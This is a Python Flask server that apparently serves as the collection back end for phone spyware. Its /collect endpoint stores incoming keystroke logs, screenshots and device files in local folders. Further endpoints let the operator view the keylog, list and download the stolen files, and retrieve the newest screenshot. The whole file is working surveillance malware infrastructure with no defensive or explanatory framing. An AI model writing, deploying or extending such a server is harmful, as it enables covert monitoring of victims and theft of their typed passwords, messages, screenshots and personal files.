import os
from flask import Flask, request, send_file, jsonify

app = Flask(__name__)
os.makedirs("logs",        exist_ok=True)
os.makedirs("screenshots", exist_ok=True)
os.makedirs("files",       exist_ok=True)

@app.route("/collect", methods=["POST"])
def collect():
    # Keystrokes
    log = request.form.get("log", "")
    if log:
        with open("logs/keylog.txt", "a") as f:
            f.write(log + "\n")

    # Screenshots
    if "screenshot" in request.files:
        img = request.files["screenshot"]
        img.save(f"screenshots/{img.filename}")

    # Phone files
    if "file" in request.files:
        uploaded = request.files["file"]
        fpath    = request.form.get("path", "unknown")
        safe     = fpath.replace("/", "_").strip("_")
        uploaded.save(f"files/{safe}_{uploaded.filename}")

    return "OK", 200

@app.route("/logs",   methods=["GET"])
def view_logs():
    if os.path.exists("logs/keylog.txt"):
        with open("logs/keylog.txt", "r") as f:
            return f"<pre>{f.read()}</pre>", 200
    return "No logs yet", 404

@app.route("/files",  methods=["GET"])
def list_files():
    return jsonify(os.listdir("files"))

@app.route("/files/<filename>", methods=["GET"])
def download_file(filename):
    path = os.path.join("files", filename)
    if os.path.exists(path):
        return send_file(path, as_attachment=True)
    return "Not found", 404

@app.route("/screenshots", methods=["GET"])
def list_screenshots():
    files = [f for f in os.listdir("screenshots") if f.endswith(".png")]
    return jsonify(files)

@app.route("/screenshots/latest", methods=["GET"])
def latest_screenshot():
    files = sorted(os.listdir("screenshots"))
    if not files:
        return "No screenshots yet", 404
    return send_file(os.path.join("screenshots", files[-1]), as_attachment=True)

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 10000))
    app.run(host="0.0.0.0", port=port)
